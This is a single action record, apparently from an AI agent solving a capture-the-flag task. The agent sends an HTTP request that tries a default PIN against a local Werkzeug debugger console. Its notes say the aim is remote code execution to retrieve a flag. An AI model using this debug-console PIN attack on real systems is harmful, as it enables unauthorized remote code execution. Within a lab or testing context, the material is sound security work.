# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 尝试默认PIN解锁Console以执行RCE

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 使用泄露Secret计算PIN并执行RCE获取flag","directly_call_identifier":"calc_werkzeug_pin_rce","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"pin=123456\u0026btn=Confirm+Pin","query-params":"__debugger__=yes\u0026cmd=pinauth","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:5003/console"},"human_readable_thought":"尝试默认PIN解锁Console以执行RCE","identifier":"calc_werkzeug_pin_rce","next_movements":[{"id":"calc_werkzeug_pin","op":"doing"}]}
```

